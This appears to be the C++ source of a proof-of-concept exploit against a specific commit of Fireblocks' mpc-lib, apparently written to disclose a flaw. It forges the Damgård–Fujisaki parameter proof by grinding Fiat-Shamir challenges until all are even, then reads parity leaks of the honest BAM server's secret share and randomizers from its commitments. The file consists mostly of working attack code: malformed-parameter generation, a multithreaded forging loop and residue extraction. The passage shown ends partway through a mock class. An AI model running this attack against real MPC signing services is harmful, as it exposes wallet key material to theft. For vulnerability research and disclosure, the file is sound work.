// ============================================================================
//  F-01 PoC -- Damgård–Fujisaki parameter ZKP: a false proof costs 2^17, not 2^128
//  Target : github.com/fireblocks/mpc-lib @ 00ae08b7f1bdbb887aedece384aca2f942aae432
//
//  WHERE
//    src/common/crypto/zero_knowledge_proof/damgard_fujisaki_zkp.c
//      damgard_fujisaki_compute_required_repetitions   (17 rounds for a 40-bit challenge)
//      damgard_fujisaki_parameters_zkp_verify           (checks only N composite, odd, coprimes)
//    include/cosigner/bam_ecdsa_cosigner.h
//      OPTIMIZED_DAMGARD_FUJISAKI_CHALLENGE_BITSIZE = 40
//    src/common/cosigner/bam_ecdsa_cosigner_server.cpp
//      verify_client_proofs_and_decommit_share_with_proof
//    src/common/crypto/zero_knowledge_proof/range_proofs.c
//      paillier_commitment_encrypt_with_exponent_zkpok_generate
//        S = t^mu  * s0^x' * s1^r      (x' = padded server share, r = its Paillier randomizer)
//        T = t^mu' * s0^alpha * s1^lambda'
//        z1 = e*x' + alpha,  z2 = e*r + lambda'   (both sent to the client)
//
//  THE BUG
//    The proof is meant to show that s0 and s1 are in <t> mod N. If s1 = -t^lambda,
//    an element outside <t> of order 2, a round verifies exactly when its challenge
//    is even. The challenges come from a Fiat-Shamir hash, so the client varies its
//    first commitment until all 17 challenges are even: 2^17 tries. Nothing in the
//    verifier stops this. The honest server then commits under the broken parameters.
//
//  WHAT IS REAL
//    * libcosigner is the unmodified build of the commit above.
//    * The honest party is the BAM SERVER, run through its public API
//      (bam_ecdsa_cosigner_server) with in-memory platform/persistency mocks of the
//      same shape as test/cosigner/bam_test.cpp. It never sees the attacker's secrets.
//    * The CLIENT is written by this PoC: it builds the malformed parameters, forges
//      the proof, and sends an ordinary X with a Schnorr proof.
//
//  HOW THE LEAK IS CHECKED  (the server's secrets cannot be observed)
//    OpenSSL is linked statically into libcosigner, so the server's r, x', alpha and
//    lambda' cannot be read from outside. Three checks are used instead:
//      1. Known values. Commitments to values the PoC chooses are built with the
//         library's commitment formula, and the residues are read back.
//      2. The real server's response. Its proof reveals z1 = e*x' + alpha and
//         z2 = e*r + lambda'. The residues read from S and T predict the parity of
//         that z. A wrong reading is right with probability 1/2, so N runs that are
//         all right happen by chance with probability 2^-N.
//      3. The library itself. The client-side check of the server's proof
//         (see "A side effect" below) passes exactly when that parity is even, so
//         it must agree with the prediction in every single run.
//
//  A SIDE EFFECT WORTH KNOWING
//    paillier_commitment_exponent_zkpok_verify recomputes the commitments from the
//    lambda values (damgard_fujisaki_create_commitment_with_private_internal) and
//    ignores the -1 factor. Under the forged parameters the client's own check of
//    the server's proof therefore fails whenever the leaked combination is odd. The
//    attacker simply skips that check; the honest server never notices anything.
//
//  EXPERIMENTS
//    A  rounds the library demands, read from the binary
//    B  forged proof accepted by damgard_fujisaki_parameters_zkp_verify (40-bit, dim 2)
//    C  controls: a sound key pair's library-made proof is accepted; the UNGROUND builder
//         is accepted on the sound key pair (self-check) and its full-length proofs are
//         rejected by the verification equation on the malformed one (40-bit and 1-bit)
//    D  exported API, dimension 1: 14 rounds
//    E  what a commitment gives away, on known values: one coset element, the same
//         element in both s, independent elements in both s, and higher-order roots
//    F  end-to-end BAM keygen against the stock server, per curve, with run 0 printed
//         in full: coset in s1 (leaks r, lambda'), coset in s0 (leaks x', alpha),
//         and well-formed parameters as the control
//    G  tries and time per forgery, measured on one thread and on all threads
//    H  cost of the forgery, from those measurements
//
//  EXIT CODE
//    0  every assertion held
//    1  at least one assertion did not hold
//
//  BUILD / RUN   (OpenSSL >= 1.1.1; tested on macOS arm64 with 3.6.4 against a Release
//                 build of the library. The Linux lines are the standard equivalent,
//                 with libcosigner.so in place of the dylib.)
//    git clone https://github.com/fireblocks/mpc-lib && cd mpc-lib
//    git checkout 00ae08b7f1bdbb887aedece384aca2f942aae432
//    cmake -S . -B build -DCMAKE_BUILD_TYPE=Release && cmake --build build -j
//    c++ -std=c++17 -O2 -DNDEBUG -g f01_df_zkp_poc.cpp \
//        -I include -I build/src/common -I src/common \
//        -L build/src/common -lcosigner \
//        $(pkg-config --cflags --libs openssl) -o f01_poc
//
//    Linux:
//      LD_LIBRARY_PATH=$PWD/build/src/common ./f01_poc k1 runs=8   # fast triage: one curve
//      LD_LIBRARY_PATH=$PWD/build/src/common ./f01_poc             # full run: three curves
//    macOS:
//      DYLD_LIBRARY_PATH=$PWD/build/src/common ./f01_poc k1 runs=8
//      DYLD_LIBRARY_PATH=$PWD/build/src/common ./f01_poc
//
//    curves: k1 r1 stark (default: all three)
//    options: runs=N (keygen runs per mode, default 24; below 8 the two "chance level"
//                  lines are reported but not asserted), threads=N, -v
// ============================================================================

#define OPENSSL_SUPPRESS_DEPRECATED 1
#include <openssl/bn.h>
#include <openssl/err.h>
#include <openssl/rand.h>
#include <openssl/sha.h>

#include "cosigner/bam_ecdsa_cosigner_server.h"
#include "cosigner/bam_key_persistency_server.h"
#include "cosigner/bam_tx_persistency_server.h"
#include "cosigner/cosigner_exception.h"
#include "cosigner/platform_service.h"
#include "crypto/commitments/damgard_fujisaki.h"
#include "crypto/commitments/damgard_fujisaki_internal.h" // struct layout; lives under src/common
#include "crypto/drng/drng.h"
#include "crypto/paillier_commitment/paillier_commitment.h"
#include "crypto/zero_knowledge_proof/range_proofs.h"
#include "crypto/zero_knowledge_proof/schnorr.h"
#include "logging/logging_t.h"

#include <algorithm>
#include <atomic>
#include <chrono>
#include <cmath>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <map>
#include <memory>
#include <mutex>
#include <optional>
#include <set>
#include <string>
#include <thread>
#include <utility>
#include <vector>

namespace fbc = fireblocks::common::cosigner;
using fbc::byte_vector_t;
using fbc::cosigner_exception;
using ::cosigner_sign_algorithm;
using cosigner_params = fbc::bam_ecdsa_cosigner::cosigner_params;

static const std::string TENANT_ID("f01-poc-tenant");
static const std::string SETUP_ID("f01-poc-setup");
static const uint64_t SERVER_ID = 3213454843; // same ids as test/cosigner/bam_test.cpp
static const uint64_t CLIENT_ID = 45234523;
static const uint32_t MAX_ROUNDS = 128; // DAMGARD_FUJISAKI_STATISTICAL_SECURITY
static const uint32_t DF_BITS = cosigner_params::TEMPORARY_DAMGARD_FUJISAKI_BITSIZE; // 2048
static const uint32_t DEPLOYED_CHALLENGE_BITS = cosigner_params::OPTIMIZED_DAMGARD_FUJISAKI_CHALLENGE_BITSIZE; // 40

// ----------------------------------------------------------------- assertions
static int g_checks = 0;
static int g_failed = 0;
static bool g_verbose = false;

#define CHECK(cond, ...)                                       \
    do                                                         \
    {                                                          \
        ++g_checks;                                            \
        if (cond)                                              \
        {                                                      \
            printf("    [ ok ] " __VA_ARGS__);                 \
            printf("\n");                                      \
        }                                                      \
        else                                                   \
        {                                                      \
            ++g_failed;                                        \
            printf("    [FAIL] " __VA_ARGS__);                 \
            printf("       ^-- assertion at %s:%d\n", __FILE__, __LINE__); \
        }                                                      \
    } while (0)

// ----------------------------------------------------------------- lib logging
// The library may log from any thread, so the counter is atomic.
static std::atomic<size_t> g_lib_errors{0};

static void lib_log_cb(int level, const char*, int, const char*, const char* message, void*)
{
    if (!message)
        return;
    if (level >= COSIGNER_LOG_LEVEL_ERROR)
        ++g_lib_errors;
    if (g_verbose)
        printf("        (lib) %s\n", message);
}

static void section(const std::string& title)
{
    printf("\n==============================================================================\n %s\n", title.c_str());
    printf("==============================================================================\n");
}

// ----------------------------------------------------------------- small utils
struct bn_freer
{
    void operator()(BIGNUM* b) const { BN_free(b); }
};
using bn_ptr = std::unique_ptr<BIGNUM, bn_freer>;

static bn_ptr bn_random_bits(int bits)
{
    bn_ptr b(BN_new());
    BN_rand(b.get(), bits, BN_RAND_TOP_ANY, BN_RAND_BOTTOM_ANY);
    return b;
}
static int bn_parity(const BIGNUM* b) { return BN_is_odd(b) ? 1 : 0; }
static byte_vector_t bn_bytes(const BIGNUM* b, size_t len)
{
    byte_vector_t out(len);
    BN_bn2binpad(b, out.data(), (int)len);
    return out;
}
static double seconds_since(const std::chrono::steady_clock::time_point& t0)
{
    return std::chrono::duration<double>(std::chrono::steady_clock::now() - t0).count();
}
static std::string human_time(double s)
{
    char buf[64];
    if (s < 10)
        snprintf(buf, sizeof(buf), "%.2f s", s);
    else if (s < 90)
        snprintf(buf, sizeof(buf), "%.1f s", s);
    else if (s < 90 * 60)
        snprintf(buf, sizeof(buf), "%.1f min", s / 60);
    else if (s < 72 * 3600)
        snprintf(buf, sizeof(buf), "%.1f h", s / 3600);
    else
        snprintf(buf, sizeof(buf), "%.1f days", s / 86400);
    return buf;
}

static elliptic_curve256_algebra_ctx_t* algebra_for(cosigner_sign_algorithm a)
{
    switch (a)
    {
        case ECDSA_SECP256K1: return elliptic_curve256_new_secp256k1_algebra();
        case ECDSA_SECP256R1: return elliptic_curve256_new_secp256r1_algebra();
        case ECDSA_STARK: return elliptic_curve256_new_stark_algebra();
        default: return nullptr;
    }
}
static const char* algo_name(cosigner_sign_algorithm a)
{
    switch (a)
    {
        case ECDSA_SECP256K1: return "ECDSA_SECP256K1";
        case ECDSA_SECP256R1: return "ECDSA_SECP256R1";
        case ECDSA_STARK: return "ECDSA_STARK";
        default: return "?";
    }
}

// ==============================================================================
//  The client's Damgård–Fujisaki parameters
//  Without a higher-order root these are built like damgard_fujisaki_generate_key_inner
//  (damgard_fujisaki.c:291): a 2048-bit Blum modulus and t = u^2. The only difference
//  from an honest key is a root of unity folded into one or both s values, which puts
//  them outside <t>.
// ==============================================================================

// What the client may multiply into an s value.
enum class root_kind
{
    none,      // s = t^lambda: well formed
    minus_one, // s = -t^lambda: order 2, outside <t>
    indep_a,   // -1 mod p and 1 mod q; independent of indep_b
    indep_b,   // 1 mod p and -1 mod q
    order_d    // a primitive d-th root of unity mod N
};

struct df_params
{
    uint32_t dimension = 0;
    uint32_t order = 2; // t = u^order, so <t> meets the order-th roots of unity at 1 only
    BIGNUM* n = nullptr;
    BIGNUM* p = nullptr;
    BIGNUM* q = nullptr;
    BIGNUM* phi = nullptr;
    BIGNUM* qinvp = nullptr;
    BIGNUM* t = nullptr;
    BIGNUM* lambda[2] = {nullptr, nullptr};
    BIGNUM* s[2] = {nullptr, nullptr};
    BIGNUM* w[2] = {nullptr, nullptr}; // the root folded into s[j], when there is one
    BN_MONT_CTX* mont = nullptr;
    BIGNUM* s_ptrs[2] = {nullptr, nullptr};
    BIGNUM* lambda_ptrs[2] = {nullptr, nullptr};
    damgard_fujisaki_public_t pub{};
    damgard_fujisaki_private_t priv{};

    ~df_params()
    {
        for (BIGNUM* b : s)
            BN_free(b);
        for (BIGNUM* b : lambda)
            BN_free(b);
        for (BIGNUM* b : w)
            BN_free(b);
        for (BIGNUM* b : {n, p, q, phi, qinvp, t})
            BN_free(b);
        BN_MONT_CTX_free(mont);
    }
};

// out = a_p (mod p) and a_q (mod q)
static void crt_value(BIGNUM* out, const BIGNUM* p, const BIGNUM* a_p, const BIGNUM* q, const BIGNUM* a_q, BN_CTX* ctx)
{
    BIGNUM* p_inv = BN_CTX_get(ctx);
    BIGNUM* k = BN_CTX_get(ctx);
    BN_mod_sub(k, a_q, a_p, q, ctx);
    BN_mod_inverse(p_inv, p, q, ctx);
    BN_mod_mul(k, k, p_inv, q, ctx);
    BN_mul(out, p, k, ctx);
    BN_add(out, out, a_p);
}

// An element of exact order d modulo a prime, for d a power of two with d | prime-1.
// An element of order dividing d has order below d exactly when its (d/2)-th power is 1.
static void primitive_root_of_unity(BIGNUM* out, const BIGNUM* prime, uint32_t d, BN_CTX* ctx)
{
    BIGNUM* v = BN_CTX_get(ctx);
    BIGNUM* e = BN_CTX_get(ctx);
    BIGNUM* h = BN_CTX_get(ctx);
    BN_sub(e, prime, BN_value_one());
    BN_div_word(e, d); // (prime - 1) / d
    BN_set_word(h, d / 2);
    for (;;)
    {
        BN_rand_range(v, prime);
        BN_mod_exp(out, v, e, prime, ctx); // some d-th root of unity
        BN_mod_exp(v, out, h, prime, ctx);
        if (!BN_is_one(v))
            return;
    }
}

// N always has exactly DF_BITS bits. With an order-d root the primes are d+1 (mod 2d),
// so (p-1)/d is odd, t = u^d has odd order, and <t> contains no d-th root of unity
// but 1.
static void df_generate(df_params& P, uint32_t dimension, root_kind kind0, root_kind kind1, uint32_t d = 2)
{
    const bool with_roots = kind0 == root_kind::order_d || kind1 == root_kind::order_d;
    const uint64_t add = with_roots ? 2ULL * d : 4;
    const uint64_t rem = with_roots ? (uint64_t)d + 1 : 3;
    const root_kind kinds[2] = {kind0, kind1};
    P.dimension = dimension;
    P.order = with_roots ? d : 2;

    BN_CTX* ctx = BN_CTX_new();
    BN_CTX_start(ctx);
    BIGNUM* tmp = BN_CTX_get(ctx);
    BIGNUM* tmp2 = BN_CTX_get(ctx);
    BIGNUM* b_add = BN_CTX_get(ctx);
    BIGNUM* b_rem = BN_CTX_get(ctx);
    BIGNUM* b_order = BN_CTX_get(ctx);
    BIGNUM* one = BN_CTX_get(ctx);
    BIGNUM* wp = BN_CTX_get(ctx);
    BIGNUM* wq = BN_CTX_get(ctx);
    BN_set_word(b_add, add);
    BN_set_word(b_rem, rem);
    BN_set_word(b_order, P.order);
    BN_one(one);

    P.n = BN_new();
    P.p = BN_new();
    P.q = BN_new();
    P.phi = BN_new();
    P.qinvp = BN_new();
    P.t = BN_new();

    for (;;)
    {
        BN_generate_prime_ex(P.p, (int)(DF_BITS / 2), 0, b_add, b_rem, nullptr);
        BN_generate_prime_ex(P.q, (int)(DF_BITS / 2), 0, b_add, b_rem, nullptr);
        BN_mul(tmp, P.p, P.q, ctx);
        if ((uint32_t)BN_num_bits(tmp) == DF_BITS && BN_cmp(P.p, P.q) != 0) // N of exactly DF_BITS bits, and p != q
        {
            BN_copy(P.n, tmp);
            break;
        }
    }
    BN_sub(P.phi, P.n, P.p);
    BN_sub(P.phi, P.phi, P.q);
    BN_add_word(P.phi, 1);
    BN_mod_inverse(P.qinvp, P.q, P.p, ctx);

    for (;;)
    {
        BN_rand_range(tmp, P.n);
        BN_gcd(tmp2, tmp, P.n, ctx);
        if (BN_is_one(tmp2))
            break;
    }
    BN_mod_exp(P.t, tmp, b_order, P.n, ctx); // t = u^order

    for (uint32_t j = 0; j < dimension; ++j)
    {
        P.lambda[j] = BN_new();
        P.s[j] = BN_new();
        BN_rand(P.lambda[j], 224, BN_RAND_TOP_ANY, BN_RAND_BOTTOM_ANY); // 2 * 112 bits, as the library does
        BN_mod_exp(P.s[j], P.t, P.lambda[j], P.n, ctx);
        if (kinds[j] != root_kind::none)
        {
            P.w[j] = BN_new();
            switch (kinds[j])
            {
                case root_kind::minus_one:
                    BN_sub(P.w[j], P.n, BN_value_one());
                    break;
                case root_kind::indep_a:
                    BN_sub(tmp, P.p, BN_value_one());
                    crt_value(P.w[j], P.p, tmp, P.q, one, ctx);
                    break;
                case root_kind::indep_b:
                    BN_sub(tmp, P.q, BN_value_one());
                    crt_value(P.w[j], P.p, one, P.q, tmp, ctx);
                    break;
                case root_kind::order_d:
                    primitive_root_of_unity(wp, P.p, P.order, ctx);
                    primitive_root_of_unity(wq, P.q, P.order, ctx);
                    crt_value(P.w[j], P.p, wp, P.q, wq, ctx);
                    break;
                default:
                    break;
            }
            BN_mod_mul(P.s[j], P.s[j], P.w[j], P.n, ctx);
        }
        P.s_ptrs[j] = P.s[j];
        P.lambda_ptrs[j] = P.lambda[j];
    }

    P.mont = BN_MONT_CTX_new();
    BN_MONT_CTX_set(P.mont, P.n, ctx);

    P.pub.dimension = dimension;
    P.pub.n = P.n;
    P.pub.s = P.s_ptrs;
    P.pub.t = P.t;
    P.pub.mont = P.mont;
    P.priv.pub = P.pub;
    P.priv.lambda = P.lambda_ptrs;
    P.priv.phi_n = P.phi;
    P.priv.p = P.p;
    P.priv.q = P.q;
    P.priv.qinvp = P.qinvp;

    BN_CTX_end(ctx);
    BN_CTX_free(ctx);
}

static byte_vector_t df_serialize_pub(const df_params& P)
{
    uint32_t len = 0;
    damgard_fujisaki_public_serialize(&P.pub, nullptr, 0, &len);
    byte_vector_t out(len);
    damgard_fujisaki_public_serialize(&P.pub, out.data(), len, &len);
    return out;
}

// Size in bits of the random part of a response (the library's own expression).
static uint32_t df_answer_bits(const damgard_fujisaki_public_t* pub, uint32_t challenge_bits)
{
    const uint32_t key_bits = (uint32_t)BN_num_bits(pub->n);
    return (2 * ZKPOK_OPTIM_L_SIZE(key_bits) + ZKPOK_OPTIM_NU_SIZE(key_bits)) * 8 + challenge_bits;
}

// Asks the library binary how many rounds verify() demands for (pub, l). Every proof
// length but the right one is turned away with ZKP_INVALID_PARAMETER before any maths;
// the right one gets all the way to the verification equation and fails there.
static uint32_t df_repetitions(const damgard_fujisaki_public_t* pub, uint32_t challenge_bits)
{
    const uint32_t n_len = ((uint32_t)BN_num_bits(pub->n) + 7) / 8;
    const uint32_t z_len = (df_answer_bits(pub, challenge_bits) + 7) / 8;
    uint8_t aad[32] = {0};
    for (uint32_t reps = 1; reps <= MAX_ROUNDS; ++reps)
    {
        byte_vector_t zeros((size_t)(n_len + z_len) * reps, 0);
        if (damgard_fujisaki_parameters_zkp_verify(pub, aad, sizeof(aad), challenge_bits, zeros.data(), (uint32_t)zeros.size()) ==
            ZKP_VERIFICATION_FAILED)
            return reps;
    }
    return 0;
}

// Shows, with the factorisation, that s[target] is not in <t>: every element of <t> is an
// order-th power mod p, and s[target] is not one.
static bool df_statement_is_false(const df_params& P, uint32_t target)
{
    BN_CTX* ctx = BN_CTX_new();
    BN_CTX_start(ctx);
    BIGNUM* e = BN_CTX_get(ctx);
    BIGNUM* r = BN_CTX_get(ctx);
    BN_sub(e, P.p, BN_value_one());
    BN_div_word(e, P.order); // (p-1)/order
    bool outside = false;
    bool inside = true;
    for (uint32_t j = 0; j < P.dimension; ++j)
    {
        BN_mod_exp(r, P.s[j], e, P.p, ctx);
        if (j == target)
            outside = !BN_is_one(r);
        else
            inside = inside && BN_is_one(r);
    }
    BN_mod_exp(r, P.t, e, P.p, ctx);
    inside = inside && BN_is_one(r);
    BN_CTX_end(ctx);
    BN_CTX_free(ctx);
    return outside && inside;
}

// For C = t^mu * s[target]^b * (order-th powers), C^((prime-1)/order) mod prime is
// root^(b mod order). Returns b mod order, or -1 when the result is not a power of root.
static int residue(const BIGNUM* C, const BIGNUM* prime, uint32_t order, const BIGNUM* root)
{
    BN_CTX* ctx = BN_CTX_new();
    BN_CTX_start(ctx);
    BIGNUM* e = BN_CTX_get(ctx);
    BIGNUM* y = BN_CTX_get(ctx);
    BIGNUM* cur = BN_CTX_get(ctx);
    BN_sub(e, prime, BN_value_one());
    BN_div_word(e, order);
    BN_mod_exp(y, C, e, prime, ctx);
    int out = -1;
    BN_one(cur);
    for (uint32_t k = 0; k < order; ++k)
    {
        if (BN_cmp(cur, y) == 0)
        {
            out = (int)k;
            break;
        }
        BN_mod_mul(cur, cur, root, prime, ctx);
    }
    BN_CTX_end(ctx);
    BN_CTX_free(ctx);
    return out;
}

// ==============================================================================
//  Forging the parameter proof
// ==============================================================================

// The library's drng (drng.c), inlined for the hot loop: SHA-512 in, 32 bytes of
// output and a 32-byte seed for the next block. The final proof uses the library's.
struct fast_drng
{
    uint8_t data[32];
    uint8_t seed[32];
    uint8_t pos;
    void init(const uint8_t s[32])
    {
        uint8_t out[SHA512_DIGEST_LENGTH];
        SHA512(s, 32, out);
        memcpy(data, out, 32);
        memcpy(seed, out + 32, 32);
        pos = 0;
    }
    void refill()
    {
        uint8_t out[SHA512_DIGEST_LENGTH];
        SHA512(seed, 32, out);
        memcpy(data, out, 32);
        memcpy(seed, out + 32, 32);
        pos = 0;
    }
    void read(uint8_t* dst, uint32_t len)
    {
        while (len > sizeof(data) - pos)
        {
            const uint8_t size = (uint8_t)(sizeof(data) - pos);
            memcpy(dst, data + pos, size);
            dst += size;
            len -= size;
            refill();
        }
        memcpy(dst, data + pos, len);
        pos = (uint8_t)(pos + len);
    }
};

// Byte image of what genarate_zkp_seed_dimension hashes:
//   aad | N | s[0..dim-1] | t | A[0 .. 127]   (128 slots, whatever the round count)
// The fixed part is absorbed once; only A[0] changes from one try to the next.
struct df_transcript
{
    SHA256_CTX base{};
    byte_vector_t tail;
    size_t a0_offset = 0;
    uint32_t a_len = 0;
    size_t hashed_bytes = 0;
};

static void append_bn(byte_vector_t& v, const BIGNUM* b, size_t len)
{
    const size_t at = v.size();
    v.resize(at + len);
    BN_bn2binpad(b, v.data() + at, (int)len);
}

static df_transcript df_build_transcript(const df_params& P, const uint8_t aad[32])
{
    df_transcript tr;
    tr.a_len = (uint32_t)BN_num_bytes(P.n);
    byte_vector_t prefix;
    prefix.insert(prefix.end(), aad, aad + 32);
    append_bn(prefix, P.n, tr.a_len);
    for (uint32_t j = 0; j < P.dimension; ++j)
        append_bn(prefix, P.s[j], tr.a_len);
    append_bn(prefix, P.t, tr.a_len);
    const size_t whole = prefix.size() & ~size_t(63);
    SHA256_Init(&tr.base);
    SHA256_Update(&tr.base, prefix.data(), whole);
    tr.hashed_bytes = whole;
    tr.tail.assign(prefix.begin() + (std::ptrdiff_t)whole, prefix.end());
    tr.a0_offset = tr.tail.size();
    tr.tail.resize(tr.tail.size() + (size_t)MAX_ROUNDS * tr.a_len, 0);
    tr.hashed_bytes += tr.tail.size();
    return tr;
}

// True when every challenge that multiplies the non-member s[target] is even.
static bool df_challenges_allow_coset(fast_drng& g, uint32_t reps, uint32_t dimension, uint32_t target, uint32_t cbytes)
{
    uint8_t buf[16];
    for (uint32_t i = 0; i < reps; ++i)
        for (uint32_t j = 0; j < dimension; ++j)
        {
            g.read(buf, cbytes);
            if (j == target && (buf[cbytes - 1] & 1))
                return false;
        }
    return true;
}

struct df_forgery
{
    byte_vector_t proof;
    uint32_t repetitions = 0;
    unsigned long long trials = 0;
    double seconds = 0;
    unsigned threads = 1;
    size_t hashed_bytes = 0;
    bool accepted = false; // the library's verify() took the proof (set by one_forgery)
};

// Builds a proof for the client's parameters. With grind = true, A[0] is varied until
// every challenge on the non-member is even. With grind = false it is one unground
// attempt: what a prover would send for these parameters without grinding.
static bool df_forge(const df_params& P, const uint8_t aad[32], uint32_t challenge_bits, uint32_t target, bool grind,
                     unsigned threads, df_forgery& out)
{
    const uint32_t reps = df_repetitions(&P.pub, challenge_bits);
    if (!reps || target >= P.dimension)
        return false;
    const uint32_t cbytes = (challenge_bits + 7) / 8;
    const uint32_t z_len = (df_answer_bits(&P.pub, challenge_bits) + 7) / 8;
    const uint32_t n_len = (uint32_t)BN_num_bytes(P.n);
    if (!grind || threads == 0)
        threads = 1;

    df_transcript tr = df_build_transcript(P, aad);

    BN_CTX* ctx = BN_CTX_new();
    BN_CTX_start(ctx);
    BIGNUM* tmp = BN_CTX_get(ctx);
    BIGNUM* t_pow_threads = BN_CTX_get(ctx);
    BIGNUM* small = BN_CTX_get(ctx);

    // The other first messages are fixed: A[i] = t^r[i].
    std::vector<bn_ptr> r(reps);
    std::vector<bn_ptr> A(reps);
    for (uint32_t i = 1; i < reps; ++i)
    {
        r[i] = bn_random_bits(256);
        A[i].reset(BN_new());
        BN_mod_exp(A[i].get(), P.t, r[i].get(), P.n, ctx);
        BN_bn2binpad(A[i].get(), tr.tail.data() + tr.a0_offset + (size_t)i * tr.a_len, (int)tr.a_len);
    }

    struct worker
    {
        BIGNUM* exp = nullptr; // exponent of A[0]
        BIGNUM* A0 = nullptr;
        byte_vector_t tail;
    };
    std::vector<worker> w(threads);
    BN_set_word(small, threads);
    BN_mod_exp(t_pow_threads, P.t, small, P.n, ctx);
    for (unsigned k = 0; k < threads; ++k)
    {
        w[k].exp = BN_new();
        BN_set_word(w[k].exp, k);
        w[k].A0 = BN_new();
        BN_set_word(small, k);
        BN_mod_exp(w[k].A0, P.t, small, P.n, ctx);
        w[k].tail = tr.tail;
    }

    std::atomic<bool> found(false);
    std::atomic<int> winner(-1);
    std::atomic<unsigned long long> trials(0);
    const auto t0 = std::chrono::steady_clock::now();

    auto work = [&](unsigned k) {
        worker& wk = w[k];
        BN_CTX* wctx = BN_CTX_new();
        uint8_t seed[32];
        for (unsigned long long iter = 0; grind || iter == 0; ++iter)
        {
            if (found.load(std::memory_order_relaxed))
                break;
            BN_bn2binpad(wk.A0, wk.tail.data() + tr.a0_offset, (int)tr.a_len);
            SHA256_CTX c = tr.base;
            SHA256_Update(&c, wk.tail.data(), wk.tail.size());
            SHA256_Final(seed, &c);
            trials.fetch_add(1, std::memory_order_relaxed);
            fast_drng g;
            g.init(seed);
            if (df_challenges_allow_coset(g, reps, P.dimension, target, cbytes))
            {
                winner.store((int)k);
                found.store(true);
                break;
            }
            // An unground attempt stops on its first try, BEFORE the commitment is stepped:
            // the commitment that went into the hashed transcript is the one that is
            // serialized, so the challenges the verifier derives are the ones we answered.
            if (!grind)
                break;
            BN_mod_mul(wk.A0, wk.A0, t_pow_threads, P.n, wctx);
            BN_add_word(wk.exp, threads);
        }
        BN_CTX_free(wctx);
    };

    std::vector<std::thread> pool;
    for (unsigned k = 1; k < threads; ++k)
        pool.emplace_back(work, k);
    work(0);
    for (auto& th : pool)
        th.join();

    out.seconds = seconds_since(t0);
    out.trials = trials.load();
    out.repetitions = reps;
    out.threads = threads;
    out.hashed_bytes = tr.hashed_bytes;

    const int k_win = winner.load();
    // An unground attempt (grind == false) is serialized whether or not its challenges
    // happened to allow the coset: the controls hand exactly that proof to the verifier.
    // It runs on one thread, so the attempt is worker 0's.
    const int k_use = (k_win >= 0) ? k_win : (grind ? -1 : 0);
    bool ok = false;
    if (k_use >= 0)
    {
        const worker& wk = w[(size_t)k_use];

        // Rebuild the challenges with the library's own drng and answer them.
        uint8_t seed[32];
        SHA256_CTX c = tr.base;
        SHA256_Update(&c, wk.tail.data(), wk.tail.size());
        SHA256_Final(seed, &c);
        drng_t* rng = nullptr;
        if (drng_new(seed, SHA256_DIGEST_LENGTH, &rng) == DRNG_SUCCESS)
        {
            out.proof.assign((size_t)(n_len + z_len) * reps, 0);
            uint8_t* ptr = out.proof.data();
            uint8_t cbin[16] = {0};
            ok = true;
            for (uint32_t i = 0; i < reps && ok; ++i)
            {
                BIGNUM* z = BN_CTX_get(ctx);
                BIGNUM* cc = BN_CTX_get(ctx);
                BN_copy(z, i == 0 ? wk.exp : r[i].get());
                for (uint32_t j = 0; j < P.dimension; ++j)
                {
                    if (drng_read_deterministic_rand(rng, cbin, cbytes) != DRNG_SUCCESS)
                        ok = false;
                    BN_bin2bn(cbin, (int)cbytes, cc);
                    BN_mask_bits(cc, (int)challenge_bits);
                    if (!BN_is_zero(cc))
                    {
                        BN_mul(tmp, cc, P.lambda[j], ctx);
                        BN_add(z, z, tmp);
                    }
                }
                BN_bn2binpad(i == 0 ? wk.A0 : A[i].get(), ptr, (int)n_len);
                BN_bn2binpad(z, ptr + n_len, (int)z_len);
                ptr += n_len + z_len;
            }
            drng_free(rng);
        }
    }
    for (auto& x : w)
    {
        BN_free(x.exp);
        BN_free(x.A0);
    }
    BN_CTX_end(ctx);
    BN_CTX_free(ctx);
    return ok;
}

// ==============================================================================
//  Reading the server's commitments. With p = 3 (mod 4) and t a square,
//  C^((p-1)/2) mod p is (-1)^b when s1 = -t^lambda (or (-1)^a when s0 is), and 1 when
//  the parameters are sound.
// ==============================================================================
static int residue_mod2(const df_params& P, const BIGNUM* C)
{
    bn_ptr minus_one(BN_new());
    BN_sub(minus_one.get(), P.p, BN_value_one());
    return residue(C, P.p, 2, minus_one.get());
}


// The library's commitment, damgard_fujisaki_create_commitment_internal
// (damgard_fujisaki.c:121): t^mu times each s[j]^x[j], modulo N.
static bn_ptr df_commit(const df_params& P, const BIGNUM* x0, const BIGNUM* x1, const BIGNUM* mu)
{
    BN_CTX* ctx = BN_CTX_new();
    bn_ptr out(BN_new());
    bn_ptr tmp(BN_new());
    BN_mod_exp(out.get(), P.t, mu, P.n, ctx);
    const BIGNUM* xs[2] = {x0, x1};
    for (uint32_t j = 0; j < P.dimension; ++j)
    {
        BN_mod_exp(tmp.get(), P.s[j], xs[j], P.n, ctx);
        BN_mod_mul(out.get(), out.get(), tmp.get(), P.n, ctx);
    }
    BN_CTX_free(ctx);
    return out;
}

// ==============================================================================
//  The honest party: BAM server, with in-memory mocks (same shape as bam_test.cpp)
// ==============================================================================
class platform final : public fbc::platform_service
{
public:
    void gen_random(size_t len, uint8_t* out) const override
    {
        if (RAND_bytes(out, (int)len) != 1)
            throw cosigner_exception(cosigner_exception::INTERNAL_ERROR);
    }
    uint64_t now_msec() const override
    {
        return (uint64_t)std::chrono::duration_cast<std::chrono::milliseconds>(
            std::chrono::steady_clock::now().time_since_epoch()).count();
    }
    const std::string get_current_tenantid() const override { return TENANT_ID; }
    uint64_t get_id_from_keyid(const std::string&) const override { return 0; }
    void derive_initial_share(const fbc::share_derivation_args&, cosigner_sign_algorithm, elliptic_curve256_scalar_t*) const override { abort(); }
    byte_vector_t encrypt_for_player(const uint64_t, const byte_vector_t& data, const std::optional<std::string>&) const override { return data; }
    byte_vector_t decrypt_message(const byte_vector_t& data) const override { return data; }
    bool backup_key(const std::string&, cosigner_sign_algorithm, const elliptic_curve256_scalar_t&, const fbc::cmp_key_metadata&, const fbc::auxiliary_keys&) override { return true; }
    void on_start_signing(const std::string&, const std::string&, const fbc::signing_data&, const std::string&, const std::set<std::string>&, const signing_type) override {}
    void fill_signing_info_from_metadata(const std::string&, std::vector<uint32_t>&) const override {}
    void fill_eddsa_signing_info_from_metadata(std::vector<fbc::eddsa_signature_data>&, const std::string&) const override {}
    void fill_bam_signing_info_from_metadata(std::vector<fbc::bam_signing_properties>&, const std::string&) const override {}
    void fill_frost_signing_info_from_metadata(std::vector<fbc::frost_signing_properties>&, const std::string&) const override {}
    bool is_client_id(uint64_t) const override { return false; }
